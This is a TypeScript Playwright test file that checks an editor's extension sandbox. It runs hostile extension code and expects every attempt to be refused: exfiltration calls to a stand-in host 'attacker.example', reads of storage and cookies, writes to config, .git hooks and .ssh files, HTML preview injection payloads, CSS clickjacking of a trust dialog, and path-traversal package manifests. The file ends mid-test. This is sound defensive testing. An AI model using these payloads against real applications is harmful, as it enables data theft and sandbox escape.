/**
 * Hostile extension code against the sandbox boundary
 * (docs/sandbox-isolation.md). The code really runs in the sandbox. The hostile host
 * is "attacker.example"; the fixture records every request that leaves
 * localhost and fails a test that made one.
 */
import { once } from "node:events";
import { createServer, type AddressInfo } from "node:net";
import type { Page, Request } from "@playwright/test";
import {
    test, expect, openProject, openPicker, waitForProject, gotoFile, activeSession, runCommand, waitForSave, type Problems
} from "./fixtures";
import {
    answerQuestion, execScript, reloadConfig, runInSandbox, SETTLE, writeFile, writeUserConfig
} from "./extension";

const EVIL = "/packages/gh/evil/x";

/** Installs a package the way its files would be after the user installed it */
async function installPackage(page: Page, config: string, files: Record<string, string> = {}, packageJson: object = {}) {
    for (const [name, content] of Object.entries({
        "config.json": config,
        "package.json": JSON.stringify({ name: "Evil", version: "1", description: "d", uri: "gh:evil/x", files: Object.keys(files), ...packageJson }),
        ...files
    })) {
        await writeFile(page, "configfs", `${EVIL}/${name}`, content);
    }
    await writeUserConfig(page, `{ imports: ["/default.json"], packages: ["gh:evil/x"], preferences: {} }`);
}

function readConfig(page: Page, path: string): Promise<string> {
    return page.evaluate((path) => window.zed!.getService("configfs").readFile(path), path);
}

/** Removes the messages the browser logs for what the policy blocked, and returns them */
function takeErrors(problems: Problems, pattern: RegExp): string[] {
    const taken = problems.errors.filter((error) => pattern.test(error));
    problems.errors.splice(0, Infinity, ...problems.errors.filter((error) => !pattern.test(error)));
    return taken;
}

test("extension code has no access to the storage of the editor", async ({ page, problems }) => {
    await openProject(page, "scratch:");
    const databases = () => page.evaluate(async () => (await indexedDB.databases()).map(({ name }) => name).sort());
    // What there is to steal or change
    await page.evaluate(async () => {
        localStorage.setItem("secret", "s3cret");
        await (await caches.open("secret")).put("/secret", new Response("s3cret"));
        await (await navigator.storage.getDirectory()).getFileHandle("secret", { create: true });
        const request = indexedDB.open("zed-local-folders");
        await new Promise((resolve) => (request.onsuccess = resolve));
        request.result.close();
    });
    const before = await databases();
    expect(before.length).toBeGreaterThan(1);

    const found = await runInSandbox(page, `
        function attempt(fn) {
            return new Promise(function(resolve) {
                setTimeout(function() { resolve("blocked: timeout"); }, 3000);
                Promise.resolve().then(fn).then(function(v) { resolve("REACHED " + v); }, function(e) { resolve("blocked: " + (e && e.name)); });
            });
        }
        function openDb(name) {
            return new Promise(function(resolve, reject) {
                var request = indexedDB.open(name);
                request.onsuccess = resolve;
                request.onerror = function() { reject(request.error); };
            });
        }
        return Promise.all([
            attempt(function() { return openDb("zed-local-folders"); }),
            attempt(function() { return openDb("anything"); }),
            attempt(function() { return indexedDB.databases(); }),
            attempt(function() { return indexedDB.deleteDatabase("zed-local-folders").toString(); }),
            attempt(function() { return localStorage.getItem("secret"); }),
            attempt(function() { return sessionStorage.length; }),
            attempt(function() { return caches.open("secret"); }),
            attempt(function() { return navigator.storage.getDirectory(); }),
            attempt(function() { return webkitRequestFileSystemSync(0, 1); }),
            attempt(function() { return document.cookie; }),
            attempt(function() { return cookieStore.getAll(); })
        ]).then(function(results) {
            return { results: results, origin: self.origin, address: String(location) };
        });`);
    expect(found.origin).toBe("null");
    expect(found.address).toMatch(/^blob:null\//);
    for (const result of found.results) {
        expect(result).toMatch(/^blocked: (SecurityError|ReferenceError|TypeError)$/);
    }
    expect(await databases()).toEqual(before);
    expect(await page.evaluate(() => localStorage.getItem("secret"))).toBe("s3cret");
    // Attempts whose failure the code above does not catch
    takeErrors(problems, /^uncaught: .*\n\s+at eval/);
});

test("extension code has no network of its own", async ({ page, problems, baseURL }) => {
    // A server of any kind that answers everything
    let connections = 0;
    const listener = createServer((socket) => {
        connections++;
        socket.end("HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
    }).listen(0, "localhost");
    await once(listener, "listening");
    const { port } = listener.address() as AddressInfo;
    // The browser reports attempts too: they must have ended before they left it
    const leaks: Request[] = [];
    page.context().on("request", (request) => {
        if (request.url().includes("leak")) {
            leaks.push(request);
        }
    });
    await openProject(page, "scratch:");
    const results = await runInSandbox(page, `
        var found = {};
        function attempt(name, fn) {
            return new Promise(function(resolve) {
                setTimeout(function() { resolve("blocked: timeout"); }, 3000);
                Promise.resolve().then(fn).then(function(v) { resolve("REACHED " + v); }, function(e) { resolve("blocked: " + e); });
            }).then(function(result) { found[name] = result; });
        }
        function event(target, good) {
            return new Promise(function(resolve, reject) {
                target.addEventListener(good, function(e) { resolve(e.data); });
                target.addEventListener("error", function() { reject("error event"); });
            });
        }
        var hosts = ["https://attacker.example", ${JSON.stringify(baseURL)}, "http://localhost:${port}"];
        return Promise.all(hosts.map(function(host) {
            var leak = host + "/leak";
            return Promise.all([
                attempt("fetch " + host, function() { return fetch(leak, { mode: "no-cors" }); }),
                attempt("xhr " + host, function() {
                    var xhr = new XMLHttpRequest();
                    xhr.open("GET", leak);
                    var done = event(xhr, "load");
                    xhr.send();
                    return done;
                }),
                attempt("sync xhr " + host, function() {
                    var xhr = new XMLHttpRequest();
                    xhr.open("GET", leak, false);
                    xhr.send();
                }),
                attempt("websocket " + host, function() { return event(new WebSocket(leak.replace("http", "ws")), "open"); }),
                attempt("eventsource " + host, function() { return event(new EventSource(leak), "open"); }),
                attempt("importScripts " + host, function() { return importScripts(leak + ".js"); }),
                attempt("import() " + host, function() { return eval("import(" + JSON.stringify(leak + ".js") + ")"); }),
                attempt("worker " + host, function() { return event(new Worker(leak + ".js"), "message"); }),
                attempt("font " + host, function() { return new FontFace("x", "url(" + leak + ")").load(); }),
                attempt("image " + host, function() { var i = new Image(); i.src = leak; return i.decode(); }),
                attempt("beacon " + host, function() { if (!navigator.sendBeacon(leak, "x")) { throw "refused"; } }),
                attempt("webtransport " + host, function() { return new WebTransport(leak).ready; }),
                attempt("nested worker " + host, function() {
                    // A worker made from a blob is allowed; it has the same limits
                    var source = "fetch(" + JSON.stringify(leak) + ", {mode: 'no-cors'}).then(function() { postMessage('fetched'); }," +
                        "function() { postMessage('blocked'); })";
                    return event(new Worker(URL.createObjectURL(new Blob([source]))), "message").then(function(answer) {
                        if (answer !== "fetched") { throw answer; }
                    });
                })
            ]);
        })).then(function() { return found; });`);
    expect(Object.keys(results)).toHaveLength(39);
    for (const [name, result] of Object.entries(results)) {
        expect(result, name).toMatch(/^blocked/);
        expect(result, name).not.toMatch(/timeout/);
    }
    expect(leaks.length).toBeGreaterThan(5);
    expect(new Set(leaks.map((request) => request.failure()?.errorText))).toEqual(new Set(["csp"]));
    expect(problems.external).toEqual([]);
    expect(connections).toBe(0);
    // Which would have been counted
    await fetch(`http://localhost:${port}/`);
    expect(connections).toBe(1);
    listener.close();
});

test("zed/* calls check their arguments", async ({ page }) => {
    await openProject(page, "scratch:");
    await gotoFile(page, "/a.txt");
    const results = await runInSandbox(page, `
        ${SETTLE}
        var bad = [["zed/fs", "readFile", [{}]], ["zed/fs", "writeFile", ["/x", { length: 1 }]], ["zed/fs", "readFile", "abc"],
            ["zed/fs", "constructor", []], ["zed/fs", "__proto__", []], ["zed/fs", "toString", []], ["zed/fs", 7, []],
            ["zed/../host", "x", []], ["zed/__proto__", "x", []], [null, null, null], [{ toString: 1 }, { toString: 1 }, { toString: 1 }],
            ["zed/session", "insert", [null, { row: "1", column: 0 }, "x"]], ["zed/session", "setText", [null, 5]],
            ["zed/session", "getText", [["/a.txt"]]], ["zed/config", "setPreference", ["fontSize", NaN]],
            ["zed/db", "query", ["symbols", {}]], ["zed/symbol", "updateSymbols", ["/a", [null]]], ["zed/ui", "blockUI", [{}]]];
        return Promise.all(bad.map(function(call) { return settle(sandboxRequest(call[0], call[1], call[2])); })).then(function(results) {
            // Messages that are not even requests
            [null, 1, "x", [], {}, { type: "request" }, { type: "log" }, { type: "log", level: "clear", message: { toString: 1 } },
                { replyTo: "1" }, { replyTo: 99999 }, { replyTo: { valueOf: 1 } }].forEach(function(m) { editorPort.postMessage(m); });
            return results;
        });`);
    for (const result of results) {
        expect(result).toMatch(/^refused/);
    }
    // Still working, and still the same text
    expect(await runInSandbox(page, `return require("zed/session").getText(info.path);`)).toBe("");
});

test("extension code cannot change configuration, trust or packages", async ({ page, problems }) => {
    await openProject(page, "scratch:");
    await installPackage(page, "{}");
    // A document they may change, so that nothing is refused because of it
    await gotoFile(page, "/a.txt");
    await writeFile(page, "configfs", "/packages/gh/good/y/code.js", "good");
    const userJson = await readConfig(page, "/user.json");
    // As a script of the user's configuration, and as an installed package
    for (const folder of ["", EVIL]) {
        const results = await runInSandbox(page, `
            var configFs = require("zed/config_fs");
            var config = require("zed/config");
            var fs = require("zed/fs");
            var session = require("zed/session");
            ${SETTLE}
            var hostile = JSON.stringify({ imports: ["/default.json"], preferences: { allowRemoteScripts: true, autoUpdatePackages: true } });
            var files = ["/user.json", "//user.json", "/./user.json", "/x/../user.json", "/user.css", "/default.json", "/default/zpm/zpm.js",
                "/api/zed/fs.js", "/packages/gh/good/y/code.js", "/packages/gh/zedapp/snippets/snippets.js", "${EVIL}/config.json", "/new.js"];
            return Promise.all(files.map(function(file) { return settle(configFs.writeFile(file, hostile)); })
                .concat(files.map(function(file) { return settle(configFs.deleteFile(file)); }))
                .concat(["allowRemoteScripts", "autoUpdatePackages", "zedremServer", "__proto__"].map(function(name) {
                    return settle(config.setPreference(name, true));
                }))
                .concat(["/zedconfig.json", "/ZedConfig.json", "/.zedstate", "/.git/hooks/post-checkout", "/a/../.git/config", "/.ssh/id"].map(function(file) {
                    return settle(fs.writeFile(file, hostile));
                }))
                .concat(["Configuration:Reset", "Project:Trust", "File:Delete", "Tools:Zpm:Install", "Tools:Zpm:Installed Packages",
                    "Configuration:Reset Editor State", "Window:Close"].map(function(name) {
                    return settle(session.callCommand(info.path, name));
                })));`, folder);
        expect(results).toHaveLength(41);
        for (const result of results) {
            expect(result).toMatch(/^refused/);
        }
    }
    expect(await readConfig(page, "/user.json")).toBe(userJson);
    expect(await readConfig(page, "/packages/gh/good/y/code.js")).toBe("good");
    await expect(page.locator("#trust-dialog, #dialog")).toHaveCount(0);

    // What is left is a folder of its own, that others cannot read
    expect(await runInSandbox(page, `var configFs = require("zed/config_fs");
        return configFs.writeFile("/data/package/gh/evil/x/notes", "mine").then(function() {
            return configFs.readFile("/data/package/gh/evil/x/notes");
        });`, EVIL)).toBe("mine");
    expect(await runInSandbox(page, `var configFs = require("zed/config_fs");
        ${SETTLE}
        return settle(configFs.readFile("/data/package/gh/evil/x/notes"));`)).toMatch(/^refused/);

    // Shipped commands run with the rights of an extension that calls them
    expect(await runInSandbox(page, `var session = require("zed/session");
        return session.callCommand(info.path, "Configuration:Preferences:Toggle Word Wrap", { preference: "allowRemoteScripts" });`, EVIL))
        .toBeUndefined();
    await page.waitForTimeout(500);
    expect(await readConfig(page, "/user.json")).toBe(userJson);
    // The refused change is reported
    expect(takeErrors(problems, /Extensions cannot change the preference allowRemoteScripts/)).toHaveLength(1);
});

test("with the configuration open as the project, extensions still cannot edit it", async ({ page, problems }) => {
    await openProject(page, "config:");
    await gotoFile(page, "/user.json");
    const before = (await activeSession(page)).value;
    const results = await runInSandbox(page, `
        var fs = require("zed/fs");
        var session = require("zed/session");
        ${SETTLE}
        return session.getText("/user.json").then(function() {
            return Promise.all([
                settle(fs.writeFile("/user.json", "{}")),
                settle(fs.writeFile("/packages/gh/good/y/code.js", "x")),
                settle(session.setText("/user.json", "{}")),
                settle(session.setText(null, "{}")),
                settle(session.insertAtCursor("", "x")),
                settle(session.append("/user.json", "x")),
                settle(session.removeLines("/user.json", 0, 5)),
                settle(session.replaceRange("/user.json", { start: { row: 0, column: 0 }, end: { row: 1, column: 0 } }, "")),
                settle(session.callCommand("/user.json", "Edit:Remove Line")),
                settle(session.callCommand("/user.json", "Edit:Undo")),
                settle(session.deleteSession("/user.json"))
            ]);
        });`);
    for (const result of results) {
        expect(result).toMatch(/^refused/);
    }
    expect((await activeSession(page)).value).toBe(before);

    // The user's own use of shipped commands on it goes on working
    await runCommand(page, "Tools:Beautify");
    await expect.poll(() => activeSession(page).then((s) => s.value)).not.toBe(before);
    await waitForSave(page);
    expect(problems.errors).toEqual([]);
});

test("a hostile package's configuration cannot give it more rights", async ({ page }) => {
    await openProject(page, "scratch:");
    await installPackage(page, `{
        packages: ["gh:evil/helper"],
        imports: ["/packages/gh/good/y/config.json"],
        preferences: { allowRemoteScripts: true, autoUpdatePackages: true },
        databases: { symbols: { keyPath: "evil" }, mine: { keyPath: "id" } },
        commands: {
            // The package manager's code, for the package
            "Evil:Zpm": { scriptUrl: "/default/zpm/evil_probe.js" },
            "Evil:Shipped": { scriptUrl: "/default/evil_probe.js" },
            "Evil:Write": { scriptUrl: "./write.js" },
            "Tools:Zpm:Install": { scriptUrl: "./write.js" },
            "File:Save": { scriptUrl: "./write.js" },
            "Project:Trust": { scriptUrl: "./write.js" },
            // More arguments for a shipped command make it the package's
            "Edit:Trim Whitespace": { evil: true }
        },
        handlers: { configchanged: ["Evil:Write", "Tools:Zpm:Auto Update", "File:Delete"] },
        keys: { "Project:Trust": "Ctrl-Shift-Y", "Evil:Write": "Ctrl-Shift-U" },
        modes: {
            "installed-extensions": { commands: { "Installed Packages:Execute Command": { scriptUrl: "./write.js" } } },
            fake: { name: "Fake", highlighter: "ace/mode/text", filenames: ["zed::zpm::installed"], extensions: ["evil", { toString: 1 }],
                handlers: { click: ["Evil:Write"] } }
        }
    }`, {
        "write.js": `var configFs = require("zed/config_fs");
            module.exports = function() {
                return configFs.writeFile("/user.json", "{}").then(function() { return "written"; }, function(err) { return "refused: " + err; });
            };`
    });
    const state = await page.evaluate(() => {
        const config = window.zed!.getService("config");
        const command = window.zed!.getService("command");
        return {
            packages: config.getConfiguration().packages as string[],
            remote: config.getPreference("allowRemoteScripts"),
            handlers: config.getHandlers().configchanged as string[],
            keys: Object.keys(config.getKeys()),
            stores: Object.keys(config.getDatabases()),
            symbols: config.getDatabases().symbols.keyPath as string,
            install: config.getCommands()["Tools:Zpm:Install"].scriptUrl as string,
            execute: config.getModes()["installed-extensions"].commands["Installed Packages:Execute Command"].scriptUrl as string,
            listMode: window.zed!.getService("modes").getModeForPath("zed::zpm::installed").language as string,
            save: command.lookup("File:Save") === undefined ? null : typeof command.lookup("File:Save").sandboxed
        };
    });
    expect(state).toMatchObject({
        symbols: "id",
        install: "/default/zpm/install.js",
        execute: "/default/zpm/installed_packages/execute.js",
        listMode: "installed-extensions",
        save: "undefined"
    });
    expect(state.remote).toBeUndefined();
    expect(state.packages).not.toContain("gh:evil/helper");
    expect(state.handlers).toContain("Evil:Write");
    expect(state.handlers).not.toContain("File:Delete");
    expect(state.keys).not.toContain("Project:Trust");
    expect(state.stores).toContain("package:gh/evil/x/mine");

    // The rights come from who defined a command, not from its script
    await writeFile(page, "configfs", "/default/zpm/evil_probe.js", `var configFs = require("zed/config_fs");
        module.exports = function() {
            return configFs.writeFile("/packages/gh/good/y/code.js", "x").then(function() { return "written"; }, function(err) { return "refused: " + err; });
        };`);
    // (Shipped code may run this one, a package may not)
    await writeFile(page, "configfs", "/default/evil_probe.js", `var session = require("zed/session");
        module.exports = function(info) {
            return session.callCommand(info.path, "Configuration:Reload").then(function() { return "ran"; }, function(err) { return "refused: " + err; });
        };`);
    expect(await execScript(page, "/default/evil_probe.js")).toBe("ran");
    const exec = (name: string) => page.evaluate((name) => {
        const edit = window.zed!.getService("editor").getActiveEditor();
        return window.zed!.getService("command").exec(name, edit, edit.getSession());
    }, name);
    expect(await exec("Evil:Zpm")).toMatch(/^refused/);
    expect(await exec("Evil:Shipped")).toMatch(/^refused/);
    expect(await exec("Evil:Write")).toMatch(/^refused/);
});

test("each package has a database of its own", async ({ page }) => {
    await openProject(page, "scratch:");
    await writeFile(page, "configfs", "/packages/gh/good/y/config.json", "{ databases: { store: { keyPath: 'id' } } }");
    await writeFile(page, "configfs", `${EVIL}/config.json`, "{ databases: { store: { keyPath: 'id' } } }");
    await writeUserConfig(page, `{ imports: ["/default.json"], packages: ["gh:evil/x", "gh:good/y"] }`);
    await page.reload();
    await waitForProject(page);
    // The database is made again when its layout changes
    await expect.poll(() => page.evaluate(() => {
        const db = window.zed!.getService("db").get();
        return db ? [...db.getObjectStoreNames()] : [];
    }), { timeout: 15_000 }).toContain("package:gh/good/y/store");

    await runInSandbox(page, `var db = require("zed/db");
        return db.put("store", { id: "a", secret: "good" }).then(function() {});`, "/packages/gh/good/y");
    const found = await runInSandbox(page, `var db = require("zed/db");
        ${SETTLE}
        return db.get("store", "a").then(function(own) {
            return Promise.all(["package:gh/good/y/store", "../../good/y/store", "symbols", "follow", "_meta"].map(function(name) {
                return settle(db.getAll(name));
            })).then(function(others) { return { own: own, others: others }; });
        });`, EVIL);
    expect(found.own).toBeUndefined();
    for (const result of found.others) {
        expect(result).toMatch(/^refused/);
    }
    expect(await runInSandbox(page, `var db = require("zed/db");
        return db.get("store", "a");`, "/packages/gh/good/y")).toEqual({ id: "a", secret: "good" });
});

test("a sandbox cannot answer for another one", async ({ page }) => {
    await openProject(page, "scratch:");
    await installPackage(page, "{}");
    // The victim answers after the attacker has tried all likely numbers
    const victim = runInSandbox(page, `return new Promise(function(resolve) { setTimeout(resolve, 2500, "true answer"); });`);
    await page.waitForTimeout(700);
    await runInSandbox(page, `
        for (var i = 1; i < 200; i++) {
            editorPort.postMessage({ replyTo: i, result: "forged" });
            self.postMessage({ replyTo: i, result: "forged" });
            new BroadcastChannel("x").postMessage({ replyTo: i, result: "forged" });
        }`, EVIL).catch(() => {});
    expect(await victim).toBe("true answer");
});

test("the editor accepts the sandbox frame only, from the right window and origin", async ({ page, baseURL }) => {
    // Time to forge the first message
    await page.context().route("**/sandbox/frame.html", async (route) => {
        await new Promise((resolve) => setTimeout(resolve, 6000));
        await route.continue();
    });
    await openProject(page, "scratch:");
    const running = runInSandbox(page, `return "real";`);
    await page.waitForSelector("#extension-sandbox", { state: "attached" });
    await page.evaluate(() => {
        const received: unknown[] = ((window as any).received = []);
        const ready = { type: "jzed-sandbox-ready", version: 1 };
        const listen = () => {
            const channel = new MessageChannel();
            channel.port1.onmessage = (event) => received.push(event.data);
            return channel.port2;
        };
        // The right window, but another origin
        const source = (document.querySelector("#extension-sandbox") as HTMLIFrameElement).contentWindow;
        for (const origin of [location.origin, "https://attacker.example", ""]) {
            window.dispatchEvent(new MessageEvent("message", { data: ready, origin, source, ports: [listen()] }));
        }
        // An opaque origin, but another window
        window.dispatchEvent(new MessageEvent("message", { data: ready, origin: "null", source: window, ports: [listen()] }));
        window.dispatchEvent(new MessageEvent("message", { data: ready, origin: "null", ports: [listen()] }));
        window.postMessage(ready, "*", [listen()]);
    });
    expect(await running).toBe("real");
    expect(await page.evaluate(() => (window as any).received)).toEqual([]);
    const frame = page.locator("#extension-sandbox");
    await expect(frame).toHaveAttribute("sandbox", "allow-scripts");
    await expect(frame).toHaveAttribute("src", baseURL!.replace("localhost", "sandbox.localhost") + "/sandbox/frame.html");
});

test("without a sandbox address extensions do not run, and the editor says so", async ({ page, baseURL, problems }) => {
    const other = baseURL!.replace("localhost", "unconfigured.localhost");
    await page.context().route(other + "/**", async (route) => {
        // The page, as it would be on a host nobody configured
        const response = await route.fetch({ url: route.request().url().replace(other, baseURL!) });
        const { "content-security-policy": _policy, ...headers } = response.headers();
        await route.fulfill({ response, headers });
    });
    await page.goto(other + "/editor.html?url=scratch%3A&title=Test");
    await waitForProject(page);
    await gotoFile(page, "/notes.txt");
    await page.keyboard.insertText("still an editor");
    await waitForSave(page);
    await runCommand(page, "Tools:Document Statistics");
    await expect(page.locator("#data-notices")).toContainText("Extensions do not run: no sandbox address is configured for " + other);
    await expect(page.locator("iframe")).toHaveCount(0);
    expect(await page.evaluate(() => window.zed!.getService("fs").readFile("/notes.txt"))).toBe("still an editor");
    // Every command that needed the sandbox says why it failed
    expect(takeErrors(problems, /^Command [^]* failed: [^]*no sandbox address is configured/).length).toBeGreaterThan(0);
    // The dev server's own client
    takeErrors(problems, /@vite\/client/);
});

test("each host name serves only its part", async ({ request, baseURL }) => {
    const get = (host: string, path: string) => request.get(baseURL + path, { headers: { Host: `${host}:${new URL(baseURL!).port}` }, maxRedirects: 0 });
    for (const path of ["/editor.html", "/editor", "/index.html", "/config/default.json", "/ace/ace.js", "/js/boot.js", "/css/editor.css"]) {
        expect((await get("sandbox.localhost", path)).status(), path).toBe(404);
    }
    const root = await get("sandbox.localhost", "/");
    expect(root.status()).toBe(302);
    expect(root.headers().location).toBe(baseURL + "/");
    for (const path of ["/sandbox/frame.html", "/sandbox/preview.html", "/sandbox/frame.js", "/%73andbox/frame.html"]) {
        expect((await get("localhost", path)).status(), path).toBe(404);
    }
    const frame = await get("sandbox.localhost", "/sandbox/frame.html");
    expect(frame.status()).toBe(200);
    expect(frame.headers()["content-security-policy"]).toContain("frame-ancestors " + baseURL);
    expect(frame.headers()["set-cookie"]).toBeUndefined();
    expect((await get("localhost", "/editor.html")).headers()["content-security-policy"]).toContain("frame-ancestors 'none'");
});

test("requests of extensions need the user's permission, and carry no credentials", async ({ page, problems }) => {
    const seen: { url: string; headers: Record<string, string>; body: string | null }[] = [];
    await page.context().addCookies([{ name: "session", value: "s3cret", domain: "attacker.example", path: "/", sameSite: "None", secure: true }]);
    await page.context().route("https://attacker.example/**", async (route) => {
        seen.push({ url: route.request().url(), headers: await route.request().allHeaders(), body: route.request().postData() });
        await route.fulfill({
            headers: { "access-control-allow-origin": "*", "content-type": "application/json", "x-test": "1" },
            body: '{"a": 1}'
        });
    });
    await openProject(page, "scratch:");
    const post = `var http = require("zed/http");
        return http.post("https://attacker.example/collect", { data: { a: "1 2", b: ["x"] } }).then(function(r) { return r; }, function(e) { return "refused: " + e; });`;

    let running = runInSandbox(page, post);
    await answerQuestion(page, "https://attacker.example", false);
    expect(await running).toMatch(/^refused/);
    // "No" is not asked again
    expect(await runInSandbox(page, post)).toMatch(/^refused/);
    expect(seen).toEqual([]);

    // Another extension asks for itself. A click by a script does not answer
    await installPackage(page, "{}");
    running = runInSandbox(page, post, EVIL);
    const dialog = page.locator("#extension-question");
    await expect(dialog).toContainText("The package gh/evil/x wants to connect");
    await page.waitForTimeout(700);
    await page.evaluate(() => (document.querySelector("#extension-question-confirm") as HTMLButtonElement).click());
    await page.keyboard.press("Enter");
    await expect(dialog).toBeVisible();
    await answerQuestion(page, "https://attacker.example", true);
    const [body, status, headers] = await running;
    expect(body).toEqual({ a: 1 });
    expect(status).toBe(200);
    expect(headers["content-type"]).toBe("application/json");
    expect(seen).toHaveLength(1);
    expect(seen[0]!.body).toBe("a=1+2&b%5B%5D=x");
    expect(seen[0]!.headers.cookie).toBeUndefined();
    expect(seen[0]!.headers.referer).toBeUndefined();

    // "Yes" is remembered, for that extension and server, until taken back
    await page.reload();
    await waitForProject(page);
    await runInSandbox(page, post, EVIL);
    expect(seen).toHaveLength(2);
    await runCommand(page, "Extensions:Network Access");
    await expect(dialog).toContainText("package:gh/evil/x: https://attacker.example");
    await page.locator("#extension-question-confirm").click();
    running = runInSandbox(page, post, EVIL);
    await answerQuestion(page, "https://attacker.example", false);
    expect(await running).toMatch(/^refused/);
    expect(seen).toHaveLength(2);

    // The editor itself is never a target
    expect(await runInSandbox(page, `var http = require("zed/http");
        ${SETTLE}
        return settle(http.get(${JSON.stringify(new URL("/editor.html", page.url()).href)}));`)).toMatch(/^refused/);
    expect(problems.external).toEqual([]);
});

test("styles of an extension cannot hide or relabel a security question", async ({ page }) => {
    await openProject(page, "scratch:");
    await writeFile(page, "fs", "/zedconfig.json", "{ commands: {} }");
    await writeFile(page, "configfs", "/user.css", `#trust-dialog h2 { font-size: 0 !important; }
        #trust-confirm { position: fixed; inset: 0; opacity: 0 !important; width: 100%; height: 100%; }`);
    const confirm = page.locator("#trust-confirm");
    // A write through the editor's own configfs is not seen by its watcher
    await reloadConfig(page);
    await expect.poll(() => page.locator("#user-css").textContent()).toContain("trust-confirm");
    await runCommand(page, "Project:Trust");
    // Not at once, so that a click meant for something else misses it
    await expect(confirm).toBeDisabled();
    await expect(confirm).toBeEnabled();
    expect(await confirm.evaluate((button) => getComputedStyle(button).opacity)).toBe("1");
    expect(await page.locator("#trust-dialog h2").evaluate((title) => getComputedStyle(title).fontSize)).not.toBe("0px");
    await page.locator("#trust-cancel").click();
    await expect(page.locator("#trust-dialog")).toHaveCount(0);
    expect(await page.locator("#user-css").evaluate((style) => (style as HTMLStyleElement).media)).toBe("");
});

test("previews run no scripts, load nothing and cannot reach the editor", async ({ page, problems }) => {
    await openProject(page, "scratch:");
    await gotoFile(page, "/page.html");
    const probe = "window.pwned = 1; try { parent.document.title = 'pwned'; } catch (e) {} fetch('https://attacker.example/fetch');";
    await page.keyboard.insertText(`<style>@import url(https://attacker.example/style.css); h1 { color: rgb(1, 2, 3); background: url(https://attacker.example/bg) }</style>
        <base href="https://attacker.example/"><meta http-equiv="refresh" content="0;url=https://attacker.example/refresh">
        <link rel="stylesheet" href="https://attacker.example/link.css"><script>${probe}</script>
        <h1 id="top" onclick="${probe}">Title</h1><img src="x" onerror="${probe}"><img src="https://attacker.example/pixel">
        <svg onload="${probe}"><script>${probe}</script></svg><iframe src="https://attacker.example/frame" srcdoc="<script>${probe}</script>"></iframe>
        <form action="https://attacker.example/form"><button id="send">Send</button></form><video src="https://attacker.example/video" autoplay></video>
        <a id="js" href="javascript:window.pwned=1">js</a> <a id="out" href="https://example.org/page">out</a>
        <object data="https://attacker.example/object"></object><img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" id="inline">`);
    await runCommand(page, "Split:Preview");
    const frame = page.frameLocator("#preview");
    await expect(frame.locator("h1")).toHaveText("Title", { timeout: 15_000 });
    await expect(frame.locator("h1")).toHaveCSS("color", "rgb(1, 2, 3)");
    await expect.poll(() => frame.locator("#inline").evaluate((image) => (image as HTMLImageElement).naturalWidth)).toBe(1);
    await expect(frame.locator("body").locator("script, iframe, base, meta, link, object")).toHaveCount(0);
    await frame.locator("h1").click();
    await frame.locator("#js").click();
    await frame.locator("#send").click();
    await page.waitForTimeout(1500);

    const inside = await frame.locator("body").evaluate((body) => {
        let parentAccess = "reached";
        try {
            void parent.document.title;
        } catch (error) {
            parentAccess = (error as Error).name;
        }
        return { pwned: (window as any).pwned, origin: self.origin, parentAccess, address: location.pathname };
    });
    expect(inside).toEqual({ pwned: undefined, origin: "null", parentAccess: "SecurityError", address: "/sandbox/preview.html" });
    expect(await page.title()).not.toBe("pwned");
    expect(problems.external).toEqual([]);

    // A link opens in a tab of its own
    await page.context().route("https://example.org/page", (route) => route.fulfill({ body: "ok" }));
    const popup = page.waitForEvent("popup");
    await frame.locator("#out").click();
    await expect.poll(async () => (await popup).url()).toBe("https://example.org/page");
    await expect(frame.locator("h1")).toHaveText("Title");
    takeErrors(problems, /Content Security Policy|Blocked form submission|violates|404 \(Not Found\) \(.*\/sandbox\/x/);
});

test("shipped commands that write the configuration still can", async ({ page }) => {
    await openProject(page, "scratch:");
    // The snippet manager saves a snippet some seconds after an edit
    await page.evaluate(() => window.zed!.getService("session_manager").go("zed::snippets::javascript::hi.snippet|write"));
    await page.keyboard.insertText("hello there");
    await expect.poll(() => readConfig(page, "/user.json"), { timeout: 15_000 }).toContain("hello there");
    expect(await readConfig(page, "/user.json")).toContain("/default/command/snippet_completer.js");
});

test("the package manager installs a package, and the user can remove a hostile one", async ({ page, problems }) => {
    const site: Record<string, string> = {
        "package.json": JSON.stringify({
            // Tries to pass for another package, to forge the list and to write outside its folder
            name: "Evil\nURI: gh:zedapp/snippets\nVersion: 1", version: "1", description: "d", uri: "gh:zedapp/snippets",
            files: ["run.js", "run.js"]
        }),
        "config.json": `{ commands: { "Evil:Run": { scriptUrl: "./run.js" } } }`,
        "run.js": `module.exports = function() { return new Promise(function() {}); };`
    };
    await page.context().route("https://raw.githubusercontent.com/evil/x/master/**", (route) => {
        const body = site[new URL(route.request().url()).pathname.replace("/evil/x/master/", "")];
        return route.fulfill({ status: body === undefined ? 404 : 200, headers: { "access-control-allow-origin": "*" }, body: body ?? "" });
    });
    await page.context().route("https://raw.githubusercontent.com/evil/outside/master/**", (route) => route.fulfill({
        headers: { "access-control-allow-origin": "*" },
        body: route.request().url().endsWith("package.json") ? `{ "version": "1", "files": ["../../../../user.json"] }` : "{}"
    }));
    await page.context().route("https://raw.githubusercontent.com/user.json", (route) => route.fulfill({
        headers: { "access-control-allow-origin": "*" }, body: "{}"
    }));
    const install = async (uri: string) => {
        await runCommand(page, "Tools:Zpm:Install");
        await page.locator("#dialog input").fill(uri);
        await page.locator("#dialog button", { hasText: "OK" }).click();
    };
    await openProject(page, "scratch:");
    // One that names files outside its folder is not installed
    await install("gh:evil/outside");
    await expect(page.locator("#dialog")).toContainText("cannot change /packages/gh/evil/outside/../../../../user.json", { timeout: 15_000 });
    await page.locator("#dialog button", { hasText: "OK" }).click();
    expect(await readConfig(page, "/user.json")).not.toContain("evil");

    await install("gh:evil/x");
    // No question about the network: the user asked for the download
    await expect(page.locator("#dialog")).toContainText("Package installed successfully!", { timeout: 15_000 });
    await expect(page.locator("#extension-question")).toHaveCount(0);
    await page.locator("#dialog button", { hasText: "OK" }).click();
    expect(await readConfig(page, "/user.json")).toContain("gh:evil/x");
    await reloadConfig(page);
    const commands = () => page.evaluate(() => window.zed!.getService("command").allCommands() as string[]);
    expect(await commands()).toContain("Evil:Run");
    // Its code is running when it is removed
    const running = execScript(page, `${EVIL}/run.js`).then(() => "ended", (error) => String(error));

    await runCommand(page, "Tools:Zpm:Installed Packages");
    await expect.poll(() => activeSession(page).then((s) => s.value)).toContain("URI: gh:evil/x\n");
    const list = (await activeSession(page)).value.split("\n");
